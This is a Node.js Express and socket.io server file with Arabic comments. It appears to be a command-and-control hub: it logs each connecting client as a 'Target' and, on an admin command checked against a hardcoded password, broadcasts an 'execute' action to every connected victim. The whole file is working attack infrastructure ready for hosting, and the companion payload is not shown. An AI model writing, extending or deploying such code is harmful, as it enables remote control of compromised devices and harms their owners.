const express = require('express');
const app = express();
const http = require('http').createServer(app);
const io = require('socket.io')(http);
const path = require('path');

// جعل فولدر public متاحاً للوصول عبر الإنترنت
app.use(express.static('public'));

// مسار صفحة التحكم للأدمن
app.get('/admin-panel', (req, res) => {
    res.sendFile(path.join(__dirname, 'public/admin.html'));
});

io.on('connection', (socket) => {
    console.log('Target Active! 💀 ID: ' + socket.id);

    // استقبال الأوامر من صفحة الأدمن
    socket.on('admin_command', (data) => {
        // التحقق من الباسورد الخاص بك
        if (data.pass === '15102009') {
            io.emit('execute', { action: data.action });
            console.log('Order Executed: ' + data.action);
        } else {
            console.log('Access Denied: Wrong Password');
        }
    });

    socket.on('disconnect', () => {
        console.log('Target Offline.');
    });
});

// التشغيل على البورت المناسب للاستضافة
const PORT = process.env.PORT || 3000;
http.listen(PORT, () => { 
    console.log('Server is running on port: ' + PORT); 
});
